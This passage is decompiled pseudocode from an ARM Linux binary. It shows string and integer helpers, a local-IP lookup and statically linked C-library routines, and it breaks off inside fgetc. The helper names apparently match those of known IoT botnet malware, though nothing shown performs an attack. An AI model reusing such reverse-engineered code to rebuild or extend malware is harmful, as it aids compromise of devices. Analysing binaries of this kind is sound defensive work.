// ---- util_strcpy @ 0000f85c ----

int util_strcpy(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  
  iVar1 = util_strlen(param_2);
  util_memcpy(param_1,param_2,iVar1 + 1);
  return iVar1;
}

// ---- util_zero @ 0000f890 ----

void util_zero(int param_1,int param_2)

{
  int iVar1;
  
  if (param_2 == 0) {
    return;
  }
  iVar1 = 0;
  do {
    *(undefined1 *)(iVar1 + param_1) = 0;
    iVar1 = iVar1 + 1;
  } while (iVar1 != param_2);
  return;
}

// ---- util_itoa @ 0000f8b4 ----

undefined1 * util_itoa(uint param_1,int param_2,undefined1 *param_3)

{
  int iVar1;
  int extraout_r1;
  uint uVar2;
  char cVar3;
  int iVar4;
  char acStack_43 [34];
  undefined1 local_21;
  
  if (param_3 != (undefined1 *)0x0) {
    if (param_1 == 0) {
      *param_3 = 0x30;
      param_3[1] = 0;
    }
    else {
      uVar2 = param_1 >> 0x1f;
      if (param_2 != 10) {
        uVar2 = 0;
      }
      local_21 = 0;
      if (uVar2 != 0) {
        param_1 = -param_1;
      }
      iVar1 = 0x20;
      do {
        iVar4 = iVar1;
        __aeabi_uidivmod(param_1,param_2);
        cVar3 = (char)extraout_r1 + '0';
        if (9 < extraout_r1) {
          cVar3 = (char)extraout_r1 + '7';
        }
        acStack_43[iVar4 + 1] = cVar3;
        param_1 = __aeabi_uidiv(param_1,param_2);
        iVar1 = iVar4 + -1;
      } while (param_1 != 0);
      if (uVar2 != 0) {
        acStack_43[iVar4] = '-';
        iVar4 = iVar4 + -1;
      }
      util_strcpy(param_3,acStack_43 + iVar4 + 1);
    }
  }
  return param_3;
}

// ---- util_stristr @ 0000f978 ----

int util_stristr(byte *param_1,int param_2,int param_3)

{
  int iVar1;
  byte *pbVar2;
  byte *pbVar3;
  uint uVar4;
  uint uVar5;
  int iVar6;
  
  iVar1 = util_strlen(param_3);
  iVar6 = 0;
  pbVar2 = param_1;
  do {
    while( true ) {
      if (param_2 < 1) {
        return -1;
      }
      pbVar3 = pbVar2 + 1;
      uVar4 = (uint)*pbVar2;
      uVar5 = (uint)*(byte *)(param_3 + iVar6);
      if (uVar4 - 0x41 < 0x1a) {
        uVar4 = uVar4 | 0x60;
      }
      if (uVar5 - 0x41 < 0x1a) {
        uVar5 = uVar5 | 0x60;
      }
      pbVar2 = pbVar3;
      if (uVar4 == uVar5) break;
      iVar6 = 0;
      param_2 = param_2 + -1;
    }
    iVar6 = iVar6 + 1;
    param_2 = param_2 + -1;
  } while (iVar1 != iVar6);
  return (int)pbVar3 - (int)param_1;
}

// ---- util_isupper @ 0000f9f4 ----

bool util_isupper(int param_1)

{
  return param_1 - 0x41U < 0x1a;
}

// ---- util_isalpha @ 0000fa08 ----

bool util_isalpha(int param_1)

{
  uint uVar1;
  
  uVar1 = param_1 - 0x61U;
  if (0x19 < param_1 - 0x61U) {
    uVar1 = param_1 - 0x41;
  }
  return uVar1 < 0x1a;
}

// ---- util_isspace @ 0000fa24 ----

bool util_isspace(int param_1)

{
  if (param_1 != 9 && param_1 != 0x20) {
    return param_1 == 10;
  }
  return true;
}

// ---- util_isdigit @ 0000fa44 ----

bool util_isdigit(int param_1)

{
  return param_1 - 0x30U < 10;
}

// ---- util_atoi @ 0000fa58 ----

uint util_atoi(byte *param_1,int param_2)

{
  byte bVar1;
  bool bVar2;
  int iVar3;
  uint uVar4;
  int iVar5;
  int extraout_r1;
  undefined4 uVar6;
  uint uVar7;
  byte *pbVar8;
  byte *pbVar9;
  uint uVar10;
  
  do {
    pbVar8 = param_1;
    param_1 = pbVar8 + 1;
    uVar7 = (uint)*pbVar8;
    iVar3 = util_isspace(uVar7);
  } while (iVar3 != 0);
  if (uVar7 == 0x2d) {
    pbVar9 = pbVar8 + 2;
    uVar7 = (uint)*param_1;
    uVar6 = 0x80000000;
    bVar2 = true;
  }
  else {
    pbVar9 = param_1;
    if (uVar7 == 0x2b) {
      pbVar9 = pbVar8 + 2;
      uVar7 = (uint)*param_1;
    }
    bVar2 = false;
    uVar6 = 0x7fffffff;
  }
  __aeabi_uidivmod(uVar6,param_2);
  uVar4 = __aeabi_uidiv(uVar6,param_2);
  iVar5 = util_isdigit(uVar7);
  uVar10 = 0;
  iVar3 = 0;
  if (iVar5 == 0) goto LAB_0000fb34;
LAB_0000fad8:
  iVar5 = uVar7 - 0x30;
  do {
    if (param_2 <= iVar5) {
LAB_0000fb64:
      if (iVar3 < 0) {
        if (bVar2) {
          uVar10 = 0x80000000;
        }
        else {
          uVar10 = 0x7fffffff;
        }
      }
      else if (bVar2) {
        uVar10 = -uVar10;
      }
      return uVar10;
    }
    if ((uVar4 < uVar10 || iVar3 < 0) || (iVar3 = 1, extraout_r1 < iVar5 && uVar10 == uVar4)) {
      bVar1 = *pbVar9;
      iVar3 = -1;
    }
    else {
      uVar10 = param_2 * uVar10 + iVar5;
      bVar1 = *pbVar9;
    }
    pbVar9 = pbVar9 + 1;
    uVar7 = (uint)bVar1;
    iVar5 = util_isdigit(uVar7);
    if (iVar5 != 0) goto LAB_0000fad8;
LAB_0000fb34:
    iVar5 = util_isalpha(uVar7);
    if (iVar5 == 0) goto LAB_0000fb64;
    iVar5 = util_isupper(uVar7);
    if (iVar5 == 0) {
      iVar5 = 0x57;
    }
    else {
      iVar5 = 0x37;
    }
    iVar5 = uVar7 - iVar5;
  } while( true );
}

// ---- util_fdgets @ 0000fbbc ----

char * util_fdgets(char *param_1,int param_2,int param_3)

{
  char cVar1;
  ssize_t sVar2;
  char *__buf;
  int iVar3;
  
  iVar3 = 0;
  __buf = param_1;
  do {
    sVar2 = read(param_3,__buf,1);
    if (sVar2 != 1) break;
    iVar3 = iVar3 + 1;
    if (param_2 <= iVar3) {
      return param_1;
    }
    cVar1 = *__buf;
    __buf = __buf + 1;
  } while (cVar1 != '\n');
  if (iVar3 == 0) {
    param_1 = (char *)0x0;
  }
  return param_1;
}

// ---- util_local_addr @ 0000fc18 ----

undefined4 util_local_addr(void)

{
  int *piVar1;
  int __fd;
  undefined4 uVar2;
  sockaddr local_24;
  socklen_t local_14;
  
  local_14 = 0x10;
  piVar1 = __GI___errno_location();
  *piVar1 = 0;
  __fd = socket(2,2,0);
  if (__fd == -1) {
    local_24.sa_data[2] = '\0';
    local_24.sa_data[3] = '\0';
    local_24.sa_data[4] = '\0';
    local_24.sa_data[5] = '\0';
  }
  else {
    builtin_strncpy(local_24.sa_data + 2,"\b\b\b\b",4);
    local_24.sa_family = 2;
    local_24.sa_data[0] = '\0';
    local_24.sa_data[1] = '5';
    connect(__fd,&local_24,0x10);
    getsockname(__fd,&local_24,&local_14);
    close(__fd);
  }
  uVar2._0_1_ = local_24.sa_data[2];
  uVar2._1_1_ = local_24.sa_data[3];
  uVar2._2_1_ = local_24.sa_data[4];
  uVar2._3_1_ = local_24.sa_data[5];
  return uVar2;
}

// ---- prctl @ 00010250 ----

int prctl(int __option,...)

{
  int iVar1;
  undefined4 in_r1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < (uint)__option) {
    iVar1 = __aeabi_read_tp(__option,in_r1,__option,DAT_00010290);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x10280)) = -extraout_r2;
    __option = -1;
  }
  return __option;
}

// ---- fd_to_DIR @ 00010720 ----

undefined4 * fd_to_DIR(undefined4 param_1,uint param_2)

{
  undefined4 *__ptr;
  void *pvVar1;
  undefined4 uVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  undefined4 uVar5;
  undefined4 *puVar6;
  undefined4 uVar7;
  int iVar8;
  
  __ptr = (undefined4 *)malloc(0x30);
  iVar8 = DAT_000107e8 + 0x10748;
  if (__ptr != (undefined4 *)0x0) {
    uVar5 = 0;
    __ptr[1] = 0;
    __ptr[4] = 0;
    __ptr[2] = 0;
    if (param_2 < 0x200) {
      uVar5 = 0x200;
    }
    __ptr[5] = param_2;
    if (param_2 < 0x200) {
      __ptr[5] = uVar5;
    }
    *__ptr = param_1;
    pvVar1 = calloc(1,__ptr[5]);
    __ptr[3] = pvVar1;
    if (pvVar1 == (void *)0x0) {
      free(__ptr);
      __ptr = (undefined4 *)0x0;
    }
    else {
      puVar6 = (undefined4 *)(iVar8 + DAT_000107ec);
      uVar2 = puVar6[1];
      uVar4 = puVar6[2];
      uVar7 = puVar6[3];
      uVar5 = puVar6[4];
      uVar3 = puVar6[5];
      __ptr[6] = *puVar6;
      __ptr[7] = uVar2;
      __ptr[8] = uVar4;
      __ptr[9] = uVar7;
      __ptr[10] = uVar5;
      __ptr[0xb] = uVar3;
    }
  }
  return __ptr;
}

// ---- fdopendir @ 000108b4 ----

DIR * fdopendir(int __fd)

{
  int iVar1;
  uint uVar2;
  DIR *pDVar3;
  int extraout_r2;
  int iVar4;
  int extraout_r2_00;
  int iVar5;
  int extraout_r3;
  stat sStack_68;
  
  iVar1 = fstat(__fd,&sStack_68);
  if (iVar1 == 0) {
    if ((sStack_68.st_mode & 0xf000) == 0x4000) {
      uVar2 = fcntl(__fd,3);
      if (uVar2 == 0xffffffff) {
        return (DIR *)0x0;
      }
      if ((uVar2 & 3) != 1) {
        pDVar3 = (DIR *)fd_to_DIR(__fd,sStack_68.st_blksize);
        return pDVar3;
      }
      iVar1 = __aeabi_read_tp();
      iVar4 = *(int *)(extraout_r2_00 + 0x10928);
      iVar5 = extraout_r3 + 0x15;
    }
    else {
      iVar1 = __aeabi_read_tp();
      iVar4 = *(int *)(extraout_r2 + 0x108f0);
      iVar5 = 0x14;
    }
    *(int *)(iVar1 + iVar4) = iVar5;
  }
  return (DIR *)0x0;
}

// ---- fgets @ 000125bc ----

char * fgets(char *__s,int __n,FILE *__stream)

{
  int iVar1;
  char *pcVar2;
  undefined4 uVar3;
  undefined4 extraout_r1;
  undefined4 extraout_r1_00;
  int extraout_r2;
  int *extraout_r2_00;
  int *piVar4;
  int *extraout_r2_01;
  int iVar5;
  uint uVar6;
  uint uVar7;
  _IO_FILE *p_Var8;
  bool bVar9;
  
  p_Var8 = __stream->_chain;
  if (p_Var8 == (_IO_FILE *)0x0) {
    iVar1 = __aeabi_read_tp();
    if (*(int *)(extraout_r2 + 0x40) != iVar1 + -0x490) {
      uVar3 = 1;
      piVar4 = (int *)(extraout_r2 + 0x38);
      do {
        iVar5 = *piVar4;
        bVar9 = true;
        if (iVar5 != 0) goto LAB_00012620;
        (*(code *)&SUB_ffff0fc0)(0,uVar3);
        uVar3 = extraout_r1;
        piVar4 = extraout_r2_00;
      } while (!bVar9);
      iVar5 = 0;
LAB_00012620:
      if (iVar5 != 0) {
        __lll_lock_wait_private((int *)(extraout_r2 + 0x38));
      }
      __stream->_old_offset = iVar1 + -0x490;
    }
    __stream->_flags2 = __stream->_flags2 + 1;
  }
  pcVar2 = fgets_unlocked(__s,__n,__stream);
  if ((p_Var8 == (_IO_FILE *)0x0) &&
     (iVar1 = __stream->_flags2 + -1, __stream->_flags2 = iVar1, iVar1 == 0)) {
    __stream->_old_offset = 0;
    do {
      uVar7 = __stream->_fileno;
      uVar3 = 0;
      piVar4 = &__stream->_fileno;
      do {
        uVar6 = *piVar4;
        bVar9 = uVar7 <= uVar6;
        if (uVar6 != uVar7) break;
        (*(code *)&SUB_ffff0fc0)(uVar7,uVar3);
        uVar3 = extraout_r1_00;
        piVar4 = extraout_r2_01;
        uVar6 = uVar7;
      } while (!bVar9);
    } while (uVar6 != uVar7);
    if (1 < (int)uVar6) {
      software_interrupt(0);
    }
  }
  return pcVar2;
}

// ---- fflush_unlocked @ 00012988 ----

int fflush_unlocked(FILE *__stream)

{
  ushort uVar1;
  int iVar2;
  uint *puVar3;
  undefined4 uVar4;
  undefined4 extraout_r1;
  uint uVar5;
  undefined4 extraout_r1_00;
  undefined4 extraout_r1_01;
  uint extraout_r1_02;
  uint extraout_r1_03;
  uint extraout_r1_04;
  uint extraout_r1_05;
  int *extraout_r2;
  uint *extraout_r2_00;
  int *piVar6;
  int *extraout_r2_01;
  uint *puVar7;
  uint *extraout_r2_02;
  ushort *puVar8;
  ushort *extraout_r2_03;
  uint *extraout_r2_04;
  int iVar9;
  uint uVar10;
  uint uVar11;
  int iVar12;
  int *piVar13;
  ushort *puVar14;
  int iVar15;
  int iVar16;
  bool bVar17;
  undefined8 uVar18;
  
  iVar15 = DAT_00012d1c + 0x1299c;
  if (__stream == *(FILE **)(iVar15 + DAT_00012d20)) {
    uVar1 = 0;
  }
  else {
    uVar1 = 0x100;
    if (__stream != (FILE *)0x0) {
      uVar1 = (ushort)__stream->_flags;
      if ((uVar1 & 0x40) == 0) {
        return uVar1 & 0x40;
      }
      iVar15 = __stdio_wcommit();
      if (iVar15 != 0) {
        return -1;
      }
      *(ushort *)&__stream->_flags = (ushort)__stream->_flags & 0xffbf;
      __stream->_IO_buf_base = __stream->_IO_read_end;
      return 0;
    }
  }
  piVar13 = *(int **)(iVar15 + DAT_00012d24);
  iVar2 = __aeabi_read_tp();
  iVar2 = iVar2 + -0x490;
  if (piVar13[2] != iVar2) {
    uVar4 = 1;
    piVar6 = piVar13;
    do {
      iVar9 = *piVar6;
      bVar17 = true;
      if (iVar9 != 0) goto LAB_00012a10;
      (*(code *)&SUB_ffff0fc0)(0,uVar4);
      uVar4 = extraout_r1;
      piVar6 = extraout_r2;
    } while (!bVar17);
    iVar9 = 0;
LAB_00012a10:
    if (iVar9 != 0) {
      __lll_lock_wait_private(piVar13);
    }
    piVar13[2] = iVar2;
  }
  puVar3 = *(uint **)(iVar15 + DAT_00012d24);
  uVar5 = puVar3[1];
  **(int **)(iVar15 + DAT_00012d28) = **(int **)(iVar15 + DAT_00012d28) + 1;
  if (uVar5 == 0) {
    puVar3[2] = 0;
    do {
      uVar5 = *puVar3;
      uVar4 = 0;
      puVar7 = puVar3;
      do {
        uVar10 = *puVar7;
        bVar17 = uVar5 <= uVar10;
        if (uVar10 != uVar5) break;
        (*(code *)&SUB_ffff0fc0)(uVar5,uVar4);
        uVar4 = extraout_r1_00;
        puVar7 = extraout_r2_00;
        uVar10 = uVar5;
      } while (!bVar17);
    } while (uVar10 != uVar5);
    if (1 < (int)uVar10) {
      software_interrupt(0);
    }
  }
  piVar13 = *(int **)(iVar15 + DAT_00012d2c);
  if (piVar13[2] != iVar2) {
    uVar4 = 1;
    piVar6 = piVar13;
    do {
      iVar9 = *piVar6;
      bVar17 = true;
      if (iVar9 != 0) goto LAB_00012aec;
      (*(code *)&SUB_ffff0fc0)(0,uVar4);
      uVar4 = extraout_r1_01;
      piVar6 = extraout_r2_01;
    } while (!bVar17);
    iVar9 = 0;
LAB_00012aec:
    if (iVar9 != 0) {
      __lll_lock_wait_private(piVar13);
    }
    piVar13[2] = iVar2;
  }
  puVar3 = *(uint **)(iVar15 + DAT_00012d2c);
  uVar5 = puVar3[1];
  puVar14 = (ushort *)**(undefined4 **)(iVar15 + DAT_00012d20);
  if (uVar5 == 0) {
    puVar3[2] = 0;
    do {
      uVar10 = *puVar3;
      uVar5 = 0;
      puVar7 = puVar3;
      do {
        uVar11 = *puVar7;
        bVar17 = uVar10 <= uVar11;
        if (uVar11 != uVar10) break;
        (*(code *)&SUB_ffff0fc0)(uVar10,uVar5);
        uVar5 = extraout_r1_02;
        puVar7 = extraout_r2_02;
        uVar11 = uVar10;
      } while (!bVar17);
    } while (uVar11 != uVar10);
    if (1 < (int)uVar11) {
      uVar5 = uVar5 + 0x81;
      software_interrupt(0);
    }
  }
  iVar9 = DAT_00012d30;
  iVar16 = 0;
  do {
    if (puVar14 == (ushort *)0x0) {
      _stdio_openlist_dec_use();
      return iVar16;
    }
    if ((*puVar14 & 0x40) != 0) {
      if (**(int **)(iVar15 + iVar9) != 2) {
        if (*(int *)(puVar14 + 0x20) != iVar2) {
          uVar5 = 1;
          puVar8 = puVar14 + 0x1c;
          do {
            iVar12 = *(int *)puVar8;
            bVar17 = true;
            if (iVar12 != 0) goto LAB_00012be8;
            (*(code *)&SUB_ffff0fc0)(0,uVar5);
            uVar5 = extraout_r1_03;
            puVar8 = extraout_r2_03;
          } while (!bVar17);
          iVar12 = 0;
LAB_00012be8:
          if (iVar12 != 0) {
            __lll_lock_wait_private(puVar14 + 0x1c);
            uVar5 = extraout_r1_04;
          }
          *(int *)(puVar14 + 0x20) = iVar2;
        }
        *(int *)(puVar14 + 0x1e) = *(int *)(puVar14 + 0x1e) + 1;
      }
      if ((((uVar1 | *puVar14) ^ 0x140) & 0x340) == 0) {
        uVar18 = __stdio_wcommit(puVar14,uVar5);
        uVar5 = (uint)((ulonglong)uVar18 >> 0x20);
        if ((int)uVar18 == 0) {
          *(undefined4 *)(puVar14 + 0xe) = *(undefined4 *)(puVar14 + 4);
          *puVar14 = *puVar14 & 0xffbf;
        }
        else {
          iVar16 = -1;
        }
      }
      if ((**(int **)(iVar15 + iVar9) != 2) &&
         (iVar12 = *(int *)(puVar14 + 0x1e), *(int *)(puVar14 + 0x1e) = iVar12 + -1,
         iVar12 + -1 == 0)) {
        puVar14[0x20] = 0;
        puVar14[0x21] = 0;
        do {
          uVar10 = *(uint *)(puVar14 + 0x1c);
          uVar5 = 0;
          puVar3 = (uint *)(puVar14 + 0x1c);
          do {
            uVar11 = *puVar3;
            bVar17 = uVar10 <= uVar11;
            if (uVar11 != uVar10) break;
            (*(code *)&SUB_ffff0fc0)(uVar10);
            uVar5 = extraout_r1_05;
            puVar3 = extraout_r2_04;
            uVar11 = uVar10;
          } while (!bVar17);
        } while (uVar11 != uVar10);
        if (1 < (int)uVar11) {
          uVar5 = uVar5 + 0x81;
          software_interrupt(0);
        }
      }
    }
    puVar14 = *(ushort **)(puVar14 + 0x10);
  } while( true );
}

// ---- fgets_unlocked @ 00012d34 ----

char * fgets_unlocked(char *__s,int __n,FILE *__stream)

{
  uint uVar1;
  byte *pbVar2;
  uint uVar3;
  byte *pbVar4;
  
  pbVar4 = (byte *)__s;
  if (0 < __n) {
    do {
      __n = __n + -1;
      if (__n == 0) break;
      pbVar2 = (byte *)__stream->_IO_write_base;
      if (pbVar2 < __stream->_IO_write_end) {
        uVar3 = (uint)*pbVar2;
        *pbVar4 = *pbVar2;
        __stream->_IO_write_base = (char *)(pbVar2 + 1);
      }
      else {
        uVar1 = fgetc_unlocked(__stream);
        uVar3 = uVar1 & 0xff;
        if (uVar1 == 0xffffffff) {
          if ((__stream->_flags & 8) != 0) {
            return (char *)0x0;
          }
          break;
        }
        *pbVar4 = (byte)uVar1;
      }
      pbVar4 = pbVar4 + 1;
    } while (uVar3 != 10);
    if (__s < pbVar4) {
      *pbVar4 = 0;
      return __s;
    }
  }
  return (char *)0x0;
}

// ---- fputs_unlocked @ 00012dd4 ----

int fputs_unlocked(char *__s,FILE *__stream)

{
  size_t __n;
  size_t sVar1;
  
  __n = strlen(__s);
  sVar1 = fwrite_unlocked(__s,1,__n,__stream);
  if (sVar1 != __n) {
    sVar1 = 0xffffffff;
  }
  return sVar1;
}

// ---- tcgetattr @ 000133d0 ----

int tcgetattr(int __fd,termios *__termios_p)

{
  int iVar1;
  void *__s;
  tcflag_t local_34;
  tcflag_t local_30;
  tcflag_t local_2c;
  tcflag_t local_28;
  cc_t local_24;
  undefined1 auStack_23 [19];
  
  iVar1 = ioctl(__fd,DAT_00013448,&local_34);
  if (iVar1 == 0) {
    __termios_p->c_oflag = local_30;
    __termios_p->c_cflag = local_2c;
    __termios_p->c_lflag = local_28;
    __termios_p->c_iflag = local_34;
    __termios_p->c_line = local_24;
    __s = mempcpy(__termios_p->c_cc,auStack_23,0x13);
    memset(__s,0,0xd);
  }
  return iVar1;
}

// ---- initstate @ 00015930 ----

char * initstate(uint __seed,char *__statebuf,size_t __statelen)

{
  int iVar1;
  int iVar2;
  int32_t *piVar3;
  undefined1 auStack_30 [20];
  
  iVar1 = DAT_000159d4 + 0x15944;
  iVar2 = iVar1 + DAT_000159d8;
  (**(code **)(iVar1 + DAT_000159e0))(auStack_30,*(undefined4 *)(iVar1 + DAT_000159dc),iVar2);
  (**(code **)(iVar1 + DAT_000159e4))(iVar2);
  piVar3 = ((random_data *)(iVar1 + DAT_000159e8))->state;
  initstate_r(__seed,__statebuf,__statelen,(random_data *)(iVar1 + DAT_000159e8));
  (**(code **)(iVar1 + DAT_000159ec))(auStack_30,1);
  return (char *)(piVar3 + -1);
}

// ---- initstate_r @ 00015bfc ----

int initstate_r(uint __seed,char *__statebuf,size_t __statelen,random_data *__buf)

{
  int iVar1;
  undefined4 uVar2;
  int iVar3;
  int extraout_r3;
  int extraout_r3_00;
  int iVar4;
  int32_t *piVar5;
  
  if (__statelen < 0x80) {
    if (__statelen < 0x20) {
      if (__statelen < 8) {
        iVar4 = __aeabi_read_tp();
        *(undefined4 *)(iVar4 + *(int *)(extraout_r3_00 + 0x15cc4)) = 0x16;
        *(undefined4 *)(iVar4 + *(int *)(DAT_00015cf0 + 0x15cd4)) = 0x16;
        return -1;
      }
      iVar4 = 0;
    }
    else if (__statelen < 0x40) {
      iVar4 = 1;
    }
    else {
      iVar4 = 2;
    }
  }
  else if (__statelen < 0x100) {
    iVar4 = 3;
  }
  else {
    iVar4 = 4;
  }
  iVar3 = DAT_00015ce4 + 0x15c10 + DAT_00015ce8;
  iVar1 = *(int *)(iVar3 + iVar4 * 4 + 0x14);
  piVar5 = (int32_t *)(__statebuf + 4);
  uVar2 = *(undefined4 *)(iVar3 + iVar4 * 4);
  __buf->rand_deg = (int)(piVar5 + iVar1);
  *(char *)((int)&__buf->rand_type + 2) = (char)uVar2;
  *(char *)((int)&__buf->rand_type + 1) = (char)iVar1;
  *(char *)&__buf->rand_type = (char)iVar4;
  __buf->state = piVar5;
  srandom_r(__seed,__buf);
  iVar1 = extraout_r3;
  if (iVar4 != 0) {
    iVar1 = ((int)__buf->rptr - (int)piVar5 >> 2) * 5 + iVar4;
  }
  __statebuf[0] = '\0';
  __statebuf[1] = '\0';
  __statebuf[2] = '\0';
  __statebuf[3] = '\0';
  if (iVar4 != 0) {
    *(int *)__statebuf = iVar1;
  }
  return 0;
}

// ---- nprocessors_onln @ 00015ea4 ----

int nprocessors_onln(void)

{
  int iVar1;
  int iVar2;
  int iVar3;
  char *pcVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  undefined4 *local_24 [2];
  
  iVar5 = DAT_00015fcc + 0x15eb8;
  iVar6 = 0;
  local_24[0] = (undefined4 *)0x0;
  iVar1 = __GI_config_open(iVar5 + DAT_00015fd0);
  iVar3 = DAT_00015fd8;
  if (iVar1 == 0) {
    iVar1 = __GI_config_open(iVar5 + DAT_00015fe0);
    if (iVar1 == 0) {
      iVar6 = 0;
    }
    else {
      pcVar4 = (char *)(iVar5 + DAT_00015fe4);
      iVar5 = iVar5 + DAT_00015fe8;
      while (iVar3 = __GI_config_read(iVar1,local_24,DAT_00015fec,iVar5), iVar3 != 0) {
        iVar3 = strcmp(pcVar4,(char *)*local_24[0]);
        if (iVar3 == 0) {
          iVar6 = iVar6 + 1;
        }
      }
    }
  }
  else {
    iVar7 = iVar5 + DAT_00015fd4;
    while (iVar2 = __GI_config_read(iVar1,local_24,DAT_00015fdc,iVar7), iVar2 != 0) {
      pcVar4 = (char *)*local_24[0];
      if ((((*pcVar4 == 'c') && (pcVar4[1] == 'p')) && (pcVar4[2] == 'u')) &&
         ((*(ushort *)((uint)(byte)pcVar4[3] * 2 + *(int *)(iVar5 + iVar3)) & 8) != 0)) {
        iVar6 = iVar6 + 1;
      }
    }
  }
  __GI_config_close(iVar1);
  if (iVar6 == 0) {
    iVar6 = 1;
  }
  return iVar6;
}

// ---- raise @ 00016ac0 ----

int raise(int __sig)

{
  int iVar1;
  uint uVar2;
  uint uVar3;
  int extraout_r2;
  uint uVar4;
  int extraout_r3;
  int extraout_r3_00;
  uint uVar5;
  uint uVar6;
  undefined8 uVar7;
  
  iVar1 = __aeabi_read_tp();
  uVar5 = *(uint *)(iVar1 + -0x428);
  uVar2 = *(uint *)(iVar1 + -0x424);
  uVar3 = uVar2;
  if (uVar5 == 0) {
    software_interrupt(0);
    *(uint *)(iVar1 + -0x428) = uVar2;
    uVar5 = uVar2;
  }
  else if (((int)uVar2 < 1) && (uVar3 = uVar5, (uVar2 & 0x7fffffff) != 0)) {
    uVar3 = -uVar2;
  }
  software_interrupt(0);
  uVar2 = uVar5;
  uVar4 = uVar3;
  if (0xfffff000 < uVar3) {
    uVar7 = __aeabi_read_tp(uVar3,uVar5,uVar3,DAT_00016ba4);
    *(int *)((int)uVar7 + *(int *)(extraout_r3 + 0x16b3c)) = -extraout_r2;
    uVar3 = 0xffffffff;
    uVar2 = (uint)((ulonglong)uVar7 >> 0x20);
    uVar4 = -extraout_r2;
  }
  uVar6 = uVar3;
  if (((uVar3 == 0xffffffff) &&
      (iVar1 = __aeabi_read_tp(0xffffffff,uVar2,uVar4,DAT_00016ba8),
      *(int *)(iVar1 + *(int *)(extraout_r3_00 + 0x16b60)) == 0x26)) &&
     (software_interrupt(0), uVar6 = uVar5, 0xfffff000 < uVar5)) {
    *(uint *)(iVar1 + *(int *)(DAT_00016bac + 0x16b90)) = -uVar5;
    uVar6 = uVar3;
  }
  return uVar6;
}

// ---- mremap @ 00017a80 ----

void * mremap(void *__addr,size_t __old_len,size_t __new_len,int __flags,...)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if ((void *)0xfffff000 < __addr) {
    iVar1 = __aeabi_read_tp(__addr,__old_len,__addr,DAT_00017ac0);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x17ab0)) = -extraout_r2;
    __addr = (void *)0xffffffff;
  }
  return __addr;
}

// ---- wcrtomb @ 000180b4 ----

size_t wcrtomb(char *__s,wchar_t __wc,mbstate_t *__ps)

{
  size_t sVar1;
  char acStack_20 [16];
  wchar_t *local_10;
  wchar_t local_c;
  
  if (__s == (char *)0x0) {
    __s = acStack_20;
    __wc = L'\0';
  }
  local_10 = &local_c;
  local_c = __wc;
  sVar1 = wcsnrtombs(__s,&local_10,1,0x10,__ps);
  if (sVar1 == 0) {
    sVar1 = 1;
  }
  return sVar1;
}

// ---- wcsrtombs @ 00018108 ----

size_t wcsrtombs(char *__dst,wchar_t **__src,size_t __len,mbstate_t *__ps)

{
  size_t sVar1;
  
  sVar1 = wcsnrtombs(__dst,__src,0xffffffff,__len,__ps);
  return sVar1;
}

// ---- wcsnrtombs @ 0001812c ----

size_t wcsnrtombs(char *__dst,wchar_t **__src,size_t __nwc,size_t __len,mbstate_t *__ps)

{
  size_t sVar1;
  wchar_t *pwVar2;
  int extraout_r2;
  wchar_t wVar3;
  int iVar4;
  char *pcVar5;
  char local_20 [20];
  
  pcVar5 = local_20;
  if ((wchar_t **)__dst == __src || __dst == (char *)0x0) {
    if (__dst == (char *)0x0) {
      __len = 0xffffffff;
      iVar4 = 0;
    }
    else {
      iVar4 = 0;
      pcVar5 = local_20;
    }
  }
  else {
    iVar4 = 1;
    pcVar5 = __dst;
  }
  if (__nwc <= __len) {
    __len = __nwc;
  }
  pwVar2 = *__src;
  sVar1 = __len;
  do {
    if (sVar1 == 0) {
LAB_000181c8:
      if (pcVar5 != local_20) {
        *__src = pwVar2;
      }
      return __len - sVar1;
    }
    wVar3 = *pwVar2;
    pwVar2 = pwVar2 + 1;
    if (0x7f < (uint)wVar3) {
      iVar4 = __aeabi_read_tp(sVar1,__src,DAT_000181e4);
      *(undefined4 *)(iVar4 + *(int *)(extraout_r2 + 0x1819c)) = 0x54;
      return 0xffffffff;
    }
    *pcVar5 = (char)wVar3;
    if ((wVar3 & 0xffU) == 0) {
      pwVar2 = (wchar_t *)0x0;
      goto LAB_000181c8;
    }
    pcVar5 = pcVar5 + iVar4;
    sVar1 = sVar1 - 1;
  } while( true );
}

// ---- fgetc @ 00018ed0 ----

int fgetc(FILE *__stream)

{
  int iVar1;
  undefined4 uVar2;
  undefined4 extraout_r1;
  undefined4 extraout_r1_00;
  byte *pbVar3;
  int *extraout_r2;
  int *piVar4;
  int *extraout_r2_00;
  int iVar5;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  bool bVar9;
  
  if (__stream->_chain == (_IO_FILE *)0x0) {
    iVar1 = __aeabi_read_tp();
    if (__stream->_old_offset != iVar1 + -0x490) {
      uVar2 = 1;
      piVar4 = &__stream->_fileno;
      do {
        iVar5 = *piVar4;
        bVar9 = true;
        if (iVar5 != 0) goto LAB_00018f50;
        (*(code *)&SUB_ffff0fc0)(0,uVar2);
        uVar2 = extraout_r1;
        piVar4 = extraout_r2;
      } while (!bVar9);
      iVar5 = 0;
LAB_00018f50:
      if (iVar5 != 0) {
        __lll_lock_wait_private(&__stream->_fileno);
      }
      __stream->_old_offset = iVar1 + -0x490;
    }
    pbVar3 = (byte *)__stream->_IO_write_base;
    __stream->_flags2 = __stream->_flags2 + 1;
    if (pbVar3 < __stream->_IO_write_end) {
      uVar8 = (uint)*pbVar3;
      __stream->_IO_write_base = (char *)(pbVar3 + 1);
    }
    else {
      uVar8 = fgetc_unlocked(__stream);
    }
    iVar1 = __stream->_flags2 + -1;
    __stream->_flags2 = iVar1;
    if (iVar1 == 0) {
      __stream->_old_offset = 0;
      do {
        uVar7 = __stream->_fileno;
        uVar2 = 0;
        piVar4 = &__stream->_fileno;
        do {
          uVar6 = *piVar4;
          bVar9 = uVar7 <= uVar6;
          if (uVar6 != uVar7) break;
          (*(code *)&SUB_ffff0fc0)(uVar7,uVar2);
          uVar2 = extraout_r1_00;
          piVar4 = extraout_r2_00;
          uVar6 = uVar7;
        } while (!bVar9);
      } while (uVar6 != uVar7);
      if (1 < (int)uVar6) {
        software_interrupt(0);
      }
    }
  }
  else {
    pbVar3 = (byte *)__stream->_IO_write_base;
    if (pbVar3 < __stream->_IO_write_end) {
